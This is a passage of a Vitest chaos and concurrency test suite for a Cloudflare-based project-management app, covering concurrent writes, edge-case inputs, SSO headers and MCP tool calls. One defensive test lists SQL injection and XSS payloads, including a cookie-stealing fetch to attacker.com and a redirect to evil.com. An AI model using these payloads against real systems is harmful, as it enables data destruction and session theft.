import { describe, it, expect, beforeEach } from 'vitest';
import * as Y from 'yjs';
import app from '../src/index';
import { FakeD1Database } from '../fakes/fake-d1';
import { FakeR2Bucket } from '../fakes/fake-r2';
import { FakeDurableObjectNamespace } from '../fakes/fake-do';
import type { Env, TaskRecord } from '../src/types';

describe('PMTool End-to-End Concurrency & Chaos Resilience Suite', () => {
  let env: Env;
  let fakeDb: FakeD1Database;
  let fakeR2: FakeR2Bucket;

  const standardAuthHeaders = {
    'Content-Type': 'application/json',
    'x-user-email': 'vlad.architect@enterprise.io',
    'x-user-name': 'Vlad Architect',
  };

  beforeEach(() => {
    fakeDb = new FakeD1Database();
    fakeR2 = new FakeR2Bucket();
    env = {
      DB: fakeDb as any,
      BLOBS: fakeR2 as any,
      WORKSPACE_SYNC: null as any,
      ENVIRONMENT: 'chaos-test',
      APP_NAME: 'PMTool-Chaos-Resilience',
    };
    env.WORKSPACE_SYNC = new FakeDurableObjectNamespace(env) as any;
  });

  async function createWorkspace(wsId: string, name: string = 'Chaos Testing Lab') {
    fakeDb._tables.workspaces.set(wsId, {
      id: wsId,
      name,
      owner_id: 'usr_vlad',
      is_team: 1,
      is_public: 1,
      created_at: new Date().toISOString(),
    });
    fakeDb._tables.workspaceMembers.set(`${wsId}:usr_vlad`, {
      workspace_id: wsId,
      user_id: 'usr_vlad',
      role: 'owner',
      created_at: new Date().toISOString(),
    });
    return wsId;
  }

  // ==========================================================================
  // SUITE 1: High Concurrency Batch Task Creation & Race Condition Updates
  // ==========================================================================
  describe('1. High Concurrency Batch Task Creation & Race-Condition Status Updates', () => {
    it('handles 50 simultaneous concurrent task creations without data corruption or lost records', async () => {
      const wsId = await createWorkspace('ws_chaos_concurrent_create', 'High Concurrency Creation WS');
      const concurrentCount = 50;

      const creationPromises = Array.from({ length: concurrentCount }).map((_, i) => {
        const req = new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
          method: 'POST',
          headers: standardAuthHeaders,
          body: JSON.stringify({
            title: `Concurrent Task #${i.toString().padStart(3, '0')}`,
            status: i % 2 === 0 ? 'todo' : 'in_progress',
            priority: i % 3 === 0 ? 'urgent' : (i % 3 === 1 ? 'high' : 'medium'),
            position: i * 10,
            swimlane: i % 2 === 0 ? 'Core Engine' : 'Frontend UI',
            estimate_hours: (i % 8) + 1,
            tags: [`Batch-${i % 5}`, 'ChaosTest'],
          }),
        });
        return app.fetch(req as any, env);
      });

      const responses = await Promise.all(creationPromises);

      // Verify all 50 HTTP responses returned 200 OK
      for (const res of responses) {
        expect(res.status).toBe(200);
        const body = (await res.json()) as any;
        expect(body.success).toBe(true);
        expect(body.task.id).toMatch(/^tsk_/);
      }

      // Query database to ensure all 50 tasks exist with unique IDs and correct attributes
      const listReq = new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
        method: 'GET',
        headers: standardAuthHeaders,
      });
      const listRes = await app.fetch(listReq as any, env);
      expect(listRes.status).toBe(200);
      const listBody = (await listRes.json()) as any;
      expect(listBody.tasks.length).toBe(concurrentCount);

      const uniqueIds = new Set(listBody.tasks.map((t: TaskRecord) => t.id));
      expect(uniqueIds.size).toBe(concurrentCount);
    });

    it('manages concurrent race-condition PATCH updates to the same task safely', async () => {
      const wsId = await createWorkspace('ws_chaos_race_patch', 'Race Patch WS');

      // 1. Create a single initial task
      const createRes = await app.fetch(
        new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
          method: 'POST',
          headers: standardAuthHeaders,
          body: JSON.stringify({
            title: 'Critical Task Under Stress',
            status: 'todo',
            priority: 'low',
            position: 100,
          }),
        }) as any,
        env
      );
      const { task } = (await createRes.json()) as any;
      const taskId = task.id;

      // 2. Fire 25 concurrent PATCH requests updating status, priority, positions simultaneously
      const patchStatuses = ['todo', 'in_progress', 'in_review', 'done'];
      const patchPriorities = ['low', 'medium', 'high', 'urgent'];

      const patchPromises = Array.from({ length: 25 }).map((_, i) => {
        const targetStatus = patchStatuses[i % patchStatuses.length];
        const targetPriority = patchPriorities[i % patchPriorities.length];
        const req = new Request(`http://localhost/api/workspaces/${wsId}/tasks/${taskId}`, {
          method: 'PATCH',
          headers: standardAuthHeaders,
          body: JSON.stringify({
            status: targetStatus,
            priority: targetPriority,
            position: i * 5,
            description: `Updated by concurrent worker #${i}`,
          }),
        });
        return app.fetch(req as any, env);
      });

      const patchResponses = await Promise.all(patchPromises);

      for (const res of patchResponses) {
        expect(res.status).toBe(200);
        const body = (await res.json()) as any;
        expect(body.success).toBe(true);
        expect(body.task.id).toBe(taskId);
      }

      // Verify the task is still in a healthy, coherent state
      const verifyRes = await app.fetch(
        new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
          method: 'GET',
          headers: standardAuthHeaders,
        }) as any,
        env
      );
      const verifyBody = (await verifyRes.json()) as any;
      expect(verifyBody.tasks.length).toBe(1);
      const finalTask = verifyBody.tasks[0];
      expect(finalTask.id).toBe(taskId);
      expect(patchStatuses).toContain(finalTask.status);
      expect(patchPriorities).toContain(finalTask.priority);
    });

    it('handles mixed concurrent read/write storm with zero crashes or corrupted responses', async () => {
      const wsId = await createWorkspace('ws_chaos_read_write_storm', 'Storm WS');

      // Pre-seed with 10 tasks
      for (let i = 0; i < 10; i++) {
        await app.fetch(
          new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
            method: 'POST',
            headers: standardAuthHeaders,
            body: JSON.stringify({ title: `Seed Task ${i}`, status: 'todo' }),
          }) as any,
          env
        );
      }

      // Run 30 concurrent operations: mix of writes, updates, batch calls, summary reads, analytics reads
      const operations: (Response | Promise<Response>)[] = [];

      for (let i = 0; i < 30; i++) {
        const opType = i % 5;
        if (opType === 0) {
          // Write single task
          operations.push(
            app.fetch(
              new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
                method: 'POST',
                headers: standardAuthHeaders,
                body: JSON.stringify({ title: `Storm Task ${i}`, status: 'in_progress', estimate_hours: 4 }),
              }) as any,
              env
            )
          );
        } else if (opType === 1) {
          // Read tasks
          operations.push(
            app.fetch(
              new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
                method: 'GET',
                headers: standardAuthHeaders,
              }) as any,
              env
            )
          );
        } else if (opType === 2) {
          // Read summary
          operations.push(
            app.fetch(
              new Request(`http://localhost/api/workspaces/${wsId}/summary`, {
                method: 'GET',
                headers: standardAuthHeaders,
              }) as any,
              env
            )
          );
        } else if (opType === 3) {
          // Read analytics
          operations.push(
            app.fetch(
              new Request(`http://localhost/api/workspaces/${wsId}/analytics`, {
                method: 'GET',
                headers: standardAuthHeaders,
              }) as any,
              env
            )
          );
        } else {
          // Batch create
          operations.push(
            app.fetch(
              new Request(`http://localhost/api/workspaces/${wsId}/tasks/batch`, {
                method: 'POST',
                headers: standardAuthHeaders,
                body: JSON.stringify({
                  tasks: [
                    { title: `Batch Storm A-${i}`, status: 'done', estimate_hours: 2 },
                    { title: `Batch Storm B-${i}`, status: 'in_review', estimate_hours: 3 },
                  ],
                }),
              }) as any,
              env
            )
          );
        }
      }

      const results = await Promise.all(operations);
      for (const res of results) {
        expect(res.status).toBe(200);
      }

      // Check final summary
      const finalSummaryRes = await app.fetch(
        new Request(`http://localhost/api/workspaces/${wsId}/summary`, {
          method: 'GET',
          headers: standardAuthHeaders,
        }) as any,
        env
      );
      const finalSummary = (await finalSummaryRes.json()) as any;
      expect(finalSummary.success).toBe(true);
      expect(finalSummary.summary.totalTasks).toBeGreaterThan(10);
    });
  });

  // ==========================================================================
  // SUITE 2: Extreme Edge Case Inputs & Security Payloads
  // ==========================================================================
  describe('2. Extreme Edge Case Inputs & Security Payloads', () => {
    it('handles empty titles, whitespace-only titles, and null fields gracefully with fallbacks', async () => {
      const wsId = await createWorkspace('ws_chaos_empty_inputs', 'Empty Inputs WS');

      // 1. Empty string title
      const emptyRes = await app.fetch(
        new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
          method: 'POST',
          headers: standardAuthHeaders,
          body: JSON.stringify({ title: '', description: '' }),
        }) as any,
        env
      );
      expect(emptyRes.status).toBe(200);
      const emptyData = (await emptyRes.json()) as any;
      expect(emptyData.task.title).toBe('Untitled Task');

      // 2. Missing title and body fields
      const missingRes = await app.fetch(
        new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
          method: 'POST',
          headers: standardAuthHeaders,
          body: JSON.stringify({}),
        }) as any,
        env
      );
      expect(missingRes.status).toBe(200);
      const missingData = (await missingRes.json()) as any;
      expect(missingData.task.title).toBe('Untitled Task');
      expect(missingData.task.status).toBe('todo');
      expect(missingData.task.priority).toBe('low');
    });

    it('persists super large text payloads (>10KB / 20KB cap) safely without memory blowup', async () => {
      const wsId = await createWorkspace('ws_chaos_large_payload', 'Large Payload WS');

      // 20KB (20,000 chars) description text payload (>10KB requirement)
      const hugeDescription = 'A'.repeat(20000);
      // 100 tags array
      const hugeTags = Array.from({ length: 100 }).map((_, i) => `Tag-Deep-Index-${i}-Segment-Alpha-Beta`);
      // 50 nested subtasks
      const hugeSubtasks = Array.from({ length: 50 }).map((_, i) => ({
        id: `sub_${i}`,
        title: `Comprehensive subtask requirement specification line ${i} with extra text payload`,
        done: i % 2 === 0,
      }));

      const createReq = new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
        method: 'POST',
        headers: standardAuthHeaders,
        body: JSON.stringify({
          title: 'Massive Payload Specification Task',
          description: hugeDescription,
          tags: hugeTags,
          subtasks: hugeSubtasks,
          estimate_hours: 120,
        }),
      });

      const res = await app.fetch(createReq as any, env);
      expect(res.status).toBe(200);
      const body = (await res.json()) as any;
      expect(body.success).toBe(true);
      expect(body.task.description.length).toBe(20000);

      // Verify retrieval from D1
      const fetchReq = new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
        method: 'GET',
        headers: standardAuthHeaders,
      });
      const fetchRes = await app.fetch(fetchReq as any, env);
      const fetchBody = (await fetchRes.json()) as any;
      const fetchedTask = fetchBody.tasks[0];
      expect(fetchedTask.description.length).toBe(20000);
      expect(JSON.parse(fetchedTask.tags).length).toBe(100);
      expect(JSON.parse(fetchedTask.subtasks).length).toBe(50);
    });

    it('safely handles multi-language Unicode, emoji clusters, RTL text, and special symbols', async () => {
      const wsId = await createWorkspace('ws_chaos_unicode', 'Unicode Lab WS');

      const complexPayloads = [
        {
          title: '🚀 Sprint 2026: ⚡ Micro-Frontend & 👨‍👩‍👧‍👦 Family Workflows',
          description: 'Testing emoji: 🌟🔥🎉🤖👾🦾🧑‍💻👩‍💻 and ZWJ clusters',
          swimlane: '🚀 Launch & 💡 Innovation',
          tags: ['🔥 High-Priority', '🤖 AI-Agents', '🌍 Global-Deploy'],
        },
        {
          title: '日本語タイトル: Cloudflare Isolates の高可用性アーキテクチャ',
          description: '分散データベース D1 と Durable Objects の同期検証を行っています。',
          swimlane: '🇯🇵 日本チーム',
          tags: ['アーキテクチャ', 'エッジコンピューティング'],
        },
        {
          title: 'العربية: توثيق البنية التحتية للحوسبة السحابية السريعة',
          description: 'نظام إدارة المهام الذكي مع دعم كامل للغة العربية واتجاه النص RTL.',
          swimlane: 'الشرق الأوسط والخليج',
          tags: ['بنية_تحتية', 'أمان'],
        },
        {
          title: 'Масштабируемость и отказоустойчивость граничных вычислений',
          description: 'Тестирование синхронизации данных через распределенные Durable Objects.',
          swimlane: 'Инфраструктура',
          tags: ['Тестирование', 'D1-База'],
        },
        {
          title: 'Mathematical Invariants: ∀x ∈ S, ∃y : f(x) = y ∧ ∑(i=0..n) x_i = Ω(log n)',
          description: 'Special math characters: ∫ ∬ ∭ ∮ ∇ ∂ √ ∞ ≈ ≠ ≤ ≥ ⊂ ⊃ ⊆ ⊇ ⊕ ⊗ ⊥',
          swimlane: 'Formal Verification',
          tags: ['Math', 'Calculus', 'Formal-Methods'],
        },
      ];

      for (const payload of complexPayloads) {
        const res = await app.fetch(
          new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
            method: 'POST',
            headers: standardAuthHeaders,
            body: JSON.stringify(payload),
          }) as any,
          env
        );
        expect(res.status).toBe(200);
        const data = (await res.json()) as any;
        expect(data.task.title).toBe(payload.title);
        expect(data.task.description).toBe(payload.description);
        expect(data.task.swimlane).toBe(payload.swimlane);
      }

      // Query all tasks back and assert identical character encoding preservation
      const listRes = await app.fetch(
        new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
          method: 'GET',
          headers: standardAuthHeaders,
        }) as any,
        env
      );
      const listBody = (await listRes.json()) as any;
      expect(listBody.tasks.length).toBe(complexPayloads.length);

      const titles = listBody.tasks.map((t: TaskRecord) => t.title);
      expect(titles).toContain('🚀 Sprint 2026: ⚡ Micro-Frontend & 👨‍👩‍👧‍👦 Family Workflows');
      expect(titles).toContain('日本語タイトル: Cloudflare Isolates の高可用性アーキテクチャ');
      expect(titles).toContain('العربية: توثيق البنية التحتية للحوسبة السحابية السريعة');
      expect(titles).toContain('Масштабируемость и отказоустойчивость граничных вычислений');
    });

    it('neutralizes SQL injection, command injection and script payload attacks via parameterized D1 queries', async () => {
      const wsId = await createWorkspace('ws_chaos_sqli', 'SQLi Defense WS');

      const injectionVectors = [
        "' OR '1'='1",
        "'; DROP TABLE tasks; --",
        "'; DROP TABLE workspaces; --",
        "'; DROP TABLE users; --",
        "' UNION SELECT id, name, email, avatar_url, created_at, null, null, null, null, null, null, null, null, null, null, null, null, null, null, null, null FROM users --",
        "admin'--",
        "' OR 1=1; --",
        '<script>alert("XSS_VULNERABILITY")</script>',
        '<img src=x onerror=alert(1)>',
        '<svg onload="fetch(\'http://attacker.com/steal?c=\'+document.cookie)">',
        '"><script>document.location="http://evil.com"</script>',
        '${7*7}',
        '{{7*7}}',
      ];

      for (let i = 0; i < injectionVectors.length; i++) {
        const payload = injectionVectors[i];
        const res = await app.fetch(
          new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
            method: 'POST',
            headers: standardAuthHeaders,
            body: JSON.stringify({
              title: `Injection Vector #${i}: ${payload}`,
              description: `Description with payload: ${payload}`,
              swimlane: `Lane ${payload}`,
              tags: [payload, 'Security-Audit'],
            }),
          }) as any,
          env
        );
        expect(res.status).toBe(200);
        const data = (await res.json()) as any;
        expect(data.success).toBe(true);
        // Stored verbatim as string literal without execution
        expect(data.task.title).toContain(payload);
      }

      // Verify that tables still exist and are NOT dropped
      const listRes = await app.fetch(
        new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
          method: 'GET',
          headers: standardAuthHeaders,
        }) as any,
        env
      );
      const listBody = (await listRes.json()) as any;
      expect(listBody.tasks.length).toBe(injectionVectors.length);
    });

    it('handles malformed JSON request bodies without crashing worker isolate', async () => {
      const wsId = await createWorkspace('ws_chaos_malformed', 'Malformed JSON WS');

      // 1. Broken JSON syntax
      const brokenJsonRes = await app.fetch(
        new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: '{"title": "Broken Json, incomplete',
        }) as any,
        env
      );
      expect(brokenJsonRes.status).toBeGreaterThanOrEqual(400);

      // 2. Non-JSON string with JSON header
      const rawStringRes = await app.fetch(
        new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: 'NOT_A_JSON_STRING',
        }) as any,
        env
      );
      expect(rawStringRes.status).toBeGreaterThanOrEqual(400);

      // 3. Null / empty body with JSON header
      const emptyBodyRes = await app.fetch(
        new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: '',
        }) as any,
        env
      );
      expect(emptyBodyRes.status).toBeGreaterThanOrEqual(400);
    });
  });

  // ==========================================================================
  // SUITE 3: Boundary Tests for Dates, Estimates, Math & Analytics
  // ==========================================================================
  describe('3. Boundary Tests for Dates, Math, Overdue Calculations & Hours Estimates', () => {
    it('handles boundary date calculations: leap years, far future, past epoch, inverted ranges', async () => {
      const wsId = await createWorkspace('ws_chaos_dates', 'Date Math WS');

      const dateScenarios = [
        { title: 'Leap Day 2028', start_date: '2028-02-29', due_date: '2028-02-29' },
        { title: 'Far Future Year 9999', start_date: '9999-01-01', due_date: '9999-12-31' },
        { title: 'Unix Epoch 1970', start_date: '1970-01-01', due_date: '1970-01-02' },
        { title: 'Inverted Range (Start > Due)', start_date: '2026-12-31', due_date: '2026-01-01' },
        { title: 'ISO 8601 Milliseconds', start_date: '2026-08-19T19:26:37.123Z', due_date: '2026-08-20T10:00:00.000Z' },
        { title: 'Timezone Offset Format', start_date: '2026-08-19T19:26:37+03:00', due_date: '2026-08-25T19:26:37+03:00' },
        { title: 'Invalid Date String', start_date: 'not-a-real-date', due_date: 'also-invalid-date' },
      ];

      for (const scenario of dateScenarios) {
        const res = await app.fetch(
          new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
            method: 'POST',
            headers: standardAuthHeaders,
            body: JSON.stringify(scenario),
          }) as any,
          env
        );
        expect(res.status).toBe(200);
        const body = (await res.json()) as any;
        expect(body.task.start_date).toBe(scenario.start_date);
        expect(body.task.due_date).toBe(scenario.due_date);
      }

      const listRes = await app.fetch(
        new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
          method: 'GET',
          headers: standardAuthHeaders,
        }) as any,
        env
      );
      const listBody = (await listRes.json()) as any;
      expect(listBody.tasks.length).toBe(dateScenarios.length);
    });

    it('correctly calculates hours estimates across fractional, negative, zero, stringified and non-numeric inputs', async () => {
      const wsId = await createWorkspace('ws_chaos_hours', 'Hours Math WS');

      const hourCases = [
        { title: 'Zero Hours', estimate_hours: 0, expected: 0 },
        { title: 'Fractional Hours (0.5)', estimate_hours: 0.5, expected: 0.5 },
        { title: 'Precise Float (3.14159)', estimate_hours: 3.14159, expected: 3.14159 },
        { title: 'Stringified Float ("16.75")', estimate_hours: '16.75', expected: 16.75 },
        { title: 'Negative Hours (-8 clamped to 0)', estimate_hours: -8, expected: 0 },
        { title: 'Large Hours (1000000 clamped to 100000)', estimate_hours: 1000000, expected: 100000 },
        { title: 'Non-numeric String ("invalid")', estimate_hours: 'invalid', expected: 0 },
        { title: 'Null Hours', estimate_hours: null, expected: 0 },
        { title: 'Undefined Hours', expected: 0 },
      ];

      for (const item of hourCases) {
        const res = await app.fetch(
          new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
            method: 'POST',
            headers: standardAuthHeaders,
            body: JSON.stringify(item),
          }) as any,
          env
        );
        expect(res.status).toBe(200);
        const data = (await res.json()) as any;
        expect(data.task.estimate_hours).toBe(item.expected);
      }

      // Verify total hours aggregation in summary endpoint
      const summaryRes = await app.fetch(
        new Request(`http://localhost/api/workspaces/${wsId}/summary`, {
          method: 'GET',
          headers: standardAuthHeaders,
        }) as any,
        env
      );
      const summaryData = (await summaryRes.json()) as any;
      expect(summaryData.success).toBe(true);

      const expectedTotalHours = hourCases.reduce((acc, curr) => acc + curr.expected, 0);
      expect(summaryData.summary.totalEstimatedHours).toBeCloseTo(expectedTotalHours, 4);
    });

    it('handles boundary conditions in workspace summary & analytics: 0 tasks (no divide by zero), 100% completion, unassigned tasks', async () => {
      // 1. Empty workspace (0 tasks) -> completionRate must be 0, not NaN or error
      const emptyWs = await createWorkspace('ws_chaos_empty_summary', 'Empty Summary WS');
      const emptySummaryRes = await app.fetch(
        new Request(`http://localhost/api/workspaces/${emptyWs}/summary`, {
          method: 'GET',
          headers: standardAuthHeaders,
        }) as any,
        env
      );
      const emptySummary = (await emptySummaryRes.json()) as any;
      expect(emptySummary.summary.totalTasks).toBe(0);
      expect(emptySummary.summary.completedTasks).toBe(0);
      expect(emptySummary.summary.completionRate).toBe(0);
      expect(Number.isNaN(emptySummary.summary.completionRate)).toBe(false);

      // 2. 100% completion workspace (all 3 tasks done)
      const completeWs = await createWorkspace('ws_chaos_100_percent', '100% Complete WS');
      for (let i = 0; i < 3; i++) {
        await app.fetch(
          new Request(`http://localhost/api/workspaces/${completeWs}/tasks`, {
            method: 'POST',
            headers: standardAuthHeaders,
            body: JSON.stringify({ title: `Done Task ${i}`, status: 'done', estimate_hours: 8 }),
          }) as any,
          env
        );
      }
      const completeSummaryRes = await app.fetch(
        new Request(`http://localhost/api/workspaces/${completeWs}/summary`, {
          method: 'GET',
          headers: standardAuthHeaders,
        }) as any,
        env
      );
      const completeSummary = (await completeSummaryRes.json()) as any;
      expect(completeSummary.summary.totalTasks).toBe(3);
      expect(completeSummary.summary.completedTasks).toBe(3);
      expect(completeSummary.summary.completionRate).toBe(100);

      // 3. Analytics workload distribution with unassigned and multi-swimlane tasks
      const analyticsWs = await createWorkspace('ws_chaos_analytics_dist', 'Analytics Dist WS');
      await app.fetch(
        new Request(`http://localhost/api/workspaces/${analyticsWs}/tasks`, {
          method: 'POST',
          headers: standardAuthHeaders,
          body: JSON.stringify({ title: 'Unassigned Task', status: 'todo', assignee_name: null, swimlane: 'Backlog' }),
        }) as any,
        env
      );
      await app.fetch(
        new Request(`http://localhost/api/workspaces/${analyticsWs}/tasks`, {
          method: 'POST',
          headers: standardAuthHeaders,
          body: JSON.stringify({ title: 'Vlad Task', status: 'in_progress', priority: 'urgent', assignee_name: 'Vlad', swimlane: 'Core' }),
        }) as any,
        env
      );

      const analyticsRes = await app.fetch(
        new Request(`http://localhost/api/workspaces/${analyticsWs}/analytics`, {
          method: 'GET',
          headers: standardAuthHeaders,
        }) as any,
        env
      );
      const analytics = (await analyticsRes.json()) as any;
      expect(analytics.analytics.tasksBySwimlane['Backlog']).toBe(1);
      expect(analytics.analytics.tasksBySwimlane['Core']).toBe(1);
      expect(analytics.analytics.workloadByAssignee['Vlad'].urgent).toBe(1);
      expect(analytics.analytics.activeSprintTasks).toBe(2);
    });
  });

  // ==========================================================================
  // SUITE 4: Cloudflare Access SSO Header Simulation & Identity States
  // ==========================================================================
  describe('4. Cloudflare Access SSO Header Simulation with Various JWT & Email States', () => {
    // Helper to generate a valid Cloudflare Access JWT format header
    function makeCfAccessJwt(payload: { email: string; name?: string; sub?: string; exp?: number }) {
      const header = btoa(JSON.stringify({ alg: 'RS256', kid: 'cf-access-key-1', typ: 'JWT' }));
      const body = btoa(JSON.stringify(payload)).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
      const signature = btoa('mock-signature-bytes').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
      return `${header}.${body}.${signature}`;
    }

    it('authenticates and provisions identity from standard Cloudflare Access JWT header', async () => {
      const jwt = makeCfAccessJwt({
        email: 'alice.security@enterprise.corp',
        name: 'Alice Security Lead',
        sub: 'cf-sub-998877',
      });

      const meReq = new Request('http://localhost/api/auth/me', {
        headers: { 'cf-access-jwt-assertion': jwt },
      });
      const meRes = await app.fetch(meReq as any, env);
      expect(meRes.status).toBe(200);
      const meData = (await meRes.json()) as any;

      expect(meData.authenticated).toBe(true);
      expect(meData.authProvider).toBe('cloudflare-access-sso');
      expect(meData.user.email).toBe('alice.security@enterprise.corp');
      expect(meData.user.name).toBe('Alice Security Lead');
      expect(meData.user.id).toMatch(/^usr_/);
    });

    it('authenticates and provisions identity from CF_Authorization Cookie', async () => {
      const jwt = makeCfAccessJwt({
        email: 'bob.devops@enterprise.corp',
        name: 'Bob DevOps',
        sub: 'cf-sub-112233',
      });

      const meReq = new Request('http://localhost/api/auth/me', {
        headers: { cookie: `session_id=xyz; CF_Authorization=${jwt}; theme=dark` },
      });
      const meRes = await app.fetch(meReq as any, env);
      expect(meRes.status).toBe(200);
      const meData = (await meRes.json()) as any;

      expect(meData.authenticated).toBe(true);
      expect(meData.user.email).toBe('bob.devops@enterprise.corp');
      expect(meData.user.name).toBe('Bob DevOps');
    });

    it('authenticates from Cloudflare Access email header cf-access-authenticated-user-email', async () => {
      const meReq = new Request('http://localhost/api/auth/me', {
        headers: {
          'cf-access-authenticated-user-email': 'charlie.cloud@enterprise.corp',
          'x-user-name': 'Charlie Architect',
        },
      });
      const meRes = await app.fetch(meReq as any, env);
      expect(meRes.status).toBe(200);
      const meData = (await meRes.json()) as any;

      expect(meData.authProvider).toBe('cloudflare-access-sso');
      expect(meData.user.email).toBe('charlie.cloud@enterprise.corp');
      expect(meData.user.name).toBe('Charlie Architect');
    });

    it('extracts name fallback from email prefix when name is omitted in SSO headers', async () => {
      const meReq = new Request('http://localhost/api/auth/me', {
        headers: {
          'cf-access-authenticated-user-email': 'elena.ro@enterprise.corp',
        },
      });
      const meRes = await app.fetch(meReq as any, env);
      const meData = (await meRes.json()) as any;
      expect(meData.user.email).toBe('elena.ro@enterprise.corp');
      expect(meData.user.name).toBe('elena.ro');
    });

    it('gracefully handles malformed, corrupted, or truncated JWT tokens and falls back safely', async () => {
      const malformedTokens = [
        'not-even-a-jwt',
        'header.only',
        'invalid.base64!!.signature',
        'header.eyJpbnZhbGlkLWpzb24iOiB0cnVl.signature',
        '',
      ];

      for (const token of malformedTokens) {
        const req = new Request('http://localhost/api/auth/me', {
          headers: {
            'cf-access-jwt-assertion': token,
            'x-user-email': 'fallback.dev@pmtool.dev',
            'x-user-name': 'Dev Fallback',
          },
        });
        const res = await app.fetch(req as any, env);
        expect(res.status).toBe(200);
        const data = (await res.json()) as any;
        expect(data.authenticated).toBe(true);
        expect(data.user.email).toBe('fallback.dev@pmtool.dev');
        expect(data.user.name).toBe('Dev Fallback');
      }
    });

    it('supports emails with aliases, plus signs, subdomains, and special characters', async () => {
      const specialEmails = [
        'vlad+alias-filter@subdomain.enterprise.co.uk',
        'dev.ops-123_456@corp-internal.network',
        'user@127.0.0.1',
      ];

      for (const email of specialEmails) {
        const req = new Request('http://localhost/api/auth/me', {
          headers: { 'cf-access-authenticated-user-email': email },
        });
        const res = await app.fetch(req as any, env);
        expect(res.status).toBe(200);
        const data = (await res.json()) as any;
        expect(data.user.email).toBe(email);
        expect(data.user.id).toMatch(/^usr_/);
      }
    });

    it('handles logout redirection for Cloudflare Access team domain and fallback', async () => {
      // 1. Without CF_ACCESS_TEAM_NAME -> redirects to /
      const res1 = await app.fetch(new Request('http://localhost/api/auth/logout') as any, env);
      expect(res1.status).toBe(302);
      expect(res1.headers.get('location')).toBe('/');

      // 2. With CF_ACCESS_TEAM_NAME -> redirects to Cloudflare Access logout URL
      const envWithTeam: Env = { ...env, CF_ACCESS_TEAM_NAME: 'myenterprise' };
      const res2 = await app.fetch(new Request('http://localhost/api/auth/logout') as any, envWithTeam);
      expect(res2.status).toBe(302);
      expect(res2.headers.get('location')).toBe('https://myenterprise.cloudflareaccess.com/cdn-cgi/access/logout');
    });
  });

  // ==========================================================================
  // SUITE 5: MCP AI Gateway Tool Invocations Under Concurrency & Chaos
  // ==========================================================================
  describe('5. MCP AI Gateway Tool Invocations Under High Concurrency & Chaos', () => {
    it('executes 40 rapid concurrent MCP AI tool invocations across multiple tool types without deadlock', async () => {
      const wsId = await createWorkspace('ws_chaos_mcp_concurrency', 'MCP Concurrency WS');
      const toolCallCount = 40;

      const toolPromises = Array.from({ length: toolCallCount }).map((_, i) => {
        const toolType = i % 4;

        if (toolType === 0) {
          // create_task
          return app.fetch(
            new Request('http://localhost/mcp/tools/call', {
              method: 'POST',
              headers: standardAuthHeaders,
              body: JSON.stringify({
                name: 'create_task',
                arguments: {
                  workspaceId: wsId,
                  title: `MCP Automated Task #${i}`,
                  priority: i % 2 === 0 ? 'urgent' : 'high',
                  status: 'in_progress',
                  swimlane: 'AI Automation',
                  tags: ['MCP', `Batch-${i}`],
                },
              }),
            }) as any,
            env
          );
        } else if (toolType === 1) {
          // create_doc
          return app.fetch(
            new Request('http://localhost/mcp/tools/call', {
              method: 'POST',
              headers: standardAuthHeaders,
              body: JSON.stringify({
                name: 'create_doc',
                arguments: {
                  workspaceId: wsId,
                  title: `MCP Spec Doc #${i}`,
                  mode: i % 2 === 0 ? 'page' : 'edgeless',
                  summary: `Autonomous doc generated at step ${i}`,
                },
              }),
            }) as any,
            env
          );
        } else if (toolType === 2) {
          // get_workspace_summary
          return app.fetch(
            new Request('http://localhost/mcp/tools/call', {
              method: 'POST',
              headers: standardAuthHeaders,
              body: JSON.stringify({
                name: 'get_workspace_summary',
                arguments: { workspaceId: wsId },
              }),
            }) as any,
            env
          );
        } else {
          // search_docs
          return app.fetch(
            new Request('http://localhost/mcp/tools/call', {
              method: 'POST',
              headers: standardAuthHeaders,
              body: JSON.stringify({
                name: 'search_docs',
                arguments: { workspaceId: wsId, query: 'Spec' },
              }),
            }) as any,
            env
          );
        }
      });

      const responses = await Promise.all(toolPromises);

      for (const res of responses) {
        expect(res.status).toBe(200);
        const data = (await res.json()) as any;
        expect(data.content).toBeDefined();
        expect(data.content.length).toBeGreaterThan(0);
      }

      // Verify created tasks count
      const listRes = await app.fetch(
        new Request(`http://localhost/api/workspaces/${wsId}/tasks`, {
          method: 'GET',
          headers: standardAuthHeaders,
        }) as any,
        env
      );
      const listBody = (await listRes.json()) as any;
      expect(listBody.tasks.length).toBe(10); // 40 / 4 = 10 create_task calls
    });

    it('returns structured error responses for unknown tools, non-existent workspaces, and missing parameters', async () => {
      const wsId = await createWorkspace('ws_chaos_mcp_errors', 'MCP Error WS');

      // 1. Unknown tool name
      const unknownToolRes = await app.fetch(
        new Request('http://localhost/mcp/tools/call', {
          method: 'POST',
          headers: standardAuthHeaders,
          body: JSON.stringify({
            name: 'quantum_gravity_teleport',
            arguments: { workspaceId: wsId },
          }),
        }) as any,
        env
      );
      const unknownToolData = (await unknownToolRes.json()) as any;
      expect(unknownToolData.isError).toBe(true);
      expect(unknownToolData.content[0].text).toContain('Unknown tool: quantum_gravity_teleport');

      // 2. Non-existent workspace
      const nonExistentWsRes = await app.fetch(
        new Request('http://localhost/mcp/tools/call', {
          method: 'POST',
          headers: standardAuthHeaders,
          body: JSON.stringify({
            name: 'create_task',
            arguments: {
